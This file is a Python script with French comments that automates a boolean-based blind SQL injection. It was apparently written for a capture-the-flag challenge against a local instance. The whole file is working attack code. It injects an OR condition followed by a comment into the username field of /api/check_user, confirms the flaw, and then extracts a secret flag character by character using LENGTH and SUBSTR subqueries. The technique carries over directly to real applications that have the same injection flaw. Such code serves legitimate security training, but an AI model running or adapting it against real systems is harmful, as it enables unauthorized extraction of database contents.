"""
Script d'exploitation automatisé pour le défi SQL Injection Blind (Boolean-based).
Extrait le flag caractère par caractère via inférence booléenne sur l'endpoint /api/check_user.
"""
import string
import requests

TARGET_URL = "http://localhost:8080"  # Adapter selon l'instance / port

def check_condition(payload_condition: str, base_url: str = TARGET_URL) -> bool:
    """
    Envoie le payload booléen.
    Si la condition est vraie, la clause 'admin' OR (condition) est satisfaite -> exists = True.
    Si la condition est fausse, 'invalid_user' OR (condition) -> exists = False.
    """
    username = f"nonexistent_user' OR ({payload_condition}) --"
    try:
        r = requests.post(f"{base_url}/api/check_user", json={"username": username}, timeout=5)
        data = r.json()
        return data.get("exists", False)
    except Exception as e:
        print(f"[!] Erreur requête : {e}")
        return False

def exploit(base_url: str = TARGET_URL):
    print(f"[*] Début de l'exfiltration SQLi Blind sur {base_url}...")
    
    # 1. Vérification que l'injection fonctionne
    if not check_condition("1=1", base_url) or check_condition("1=2", base_url):
        print("[-] L'injection booléenne n'a pas répondu comme attendu.")
        return None

    print("[+] Vulnérabilité d'inférence booléenne confirmée !")
    
    # 2. Détermination de la longueur du flag
    length = 0
    for l in range(1, 60):
        cond = f"(SELECT LENGTH(flag) FROM secret_vault WHERE vault_name = 'vault_root_master') = {l}"
        if check_condition(cond, base_url):
            length = l
            break
            
    print(f"[+] Longueur du flag détectée : {length} caractères")
    if length == 0:
        length = 40  # Fallback

    # 3. Extraction caractère par caractère
    charset = string.ascii_letters + string.digits + "{}_-!@$"
    flag = ""

    for pos in range(1, length + 1):
        found = False
        for char in charset:
            cond = f"(SELECT SUBSTR(flag, {pos}, 1) FROM secret_vault WHERE vault_name = 'vault_root_master') = '{char}'"
            if check_condition(cond, base_url):
                flag += char
                print(f"[+] Position {pos}/{length} -> {flag}")
                found = True
                break
        if not found:
            flag += "?"
            print(f"[-] Caractère non trouvé à la position {pos}")

    print(f"\n[🏆] Flag extrait avec succès : {flag}")
    return flag

if __name__ == "__main__":
    import sys
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    exploit(url)
